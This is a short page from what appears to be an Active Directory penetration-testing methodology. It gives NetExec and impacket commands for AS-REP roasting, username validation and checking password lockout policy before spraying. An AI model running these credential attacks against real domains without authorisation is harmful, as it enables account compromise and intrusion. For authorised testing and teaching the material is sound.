# Username - No Password

Back to [Active Directory](README.md) | Related: [AD Methodology](methodology.md)

Use this phase when you have a username or user list but no valid password.

## AS-REP Roasting

```bash
nxc ldap <DC_IP> -u <USERS_FILE> -p '' --asreproast <ASREP_OUTPUT>
impacket-GetNPUsers '<DOMAIN>/' -usersfile <USERS_FILE> -dc-ip <DC_IP> -no-pass
```

See [AS-REP Roasting](../initial-attacks/asreproasting.md) for cracking and Windows options.

## Validate Usernames

```bash
nxc smb <DC_IP> -u <USERS_FILE> -p '' --continue-on-success
```

Treat any response difference as a hypothesis, not proof. Confirm with a second check.

## Before Spraying

Check the password policy and lockout threshold first. See [Password Spraying](../initial-attacks/password-spraying.md).

```bash
nxc smb <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --pass-pol
```
